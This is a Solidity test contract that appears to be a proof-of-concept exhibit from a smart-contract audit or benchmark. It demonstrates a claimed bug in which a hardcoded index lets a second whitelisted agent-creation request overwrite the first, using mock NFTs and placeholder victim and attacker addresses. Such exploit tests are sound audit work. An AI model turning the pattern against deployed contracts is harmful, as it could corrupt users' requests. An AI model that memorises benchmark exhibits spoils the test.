// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);
        _victim(victim);
        _attacker(address(0xCAFE));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);
        nft.mint(victim, 1);

        vm.prank(victim);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(
            projectId, "proposal", address(0), "url1", 1
        );

        // Allow the victim to attempt a second whitelist agent creation.
        blueprint.resetAgentCreationStatus(victim, 1);

        vm.prank(victim);
        bytes32 req2 = blueprint.createAgentWithWhitelistUsers(
            projectId, "proposal", address(0), "url2", 1
        );

        // Claimed bug: hardcoded index 0 makes the second request overwrite the first.
        assertEq(req1, req2, "request IDs should collide");
        assertEq(blueprint.getLatestDeploymentRequestID(victim), req2, "latest should be req2");
    }
}
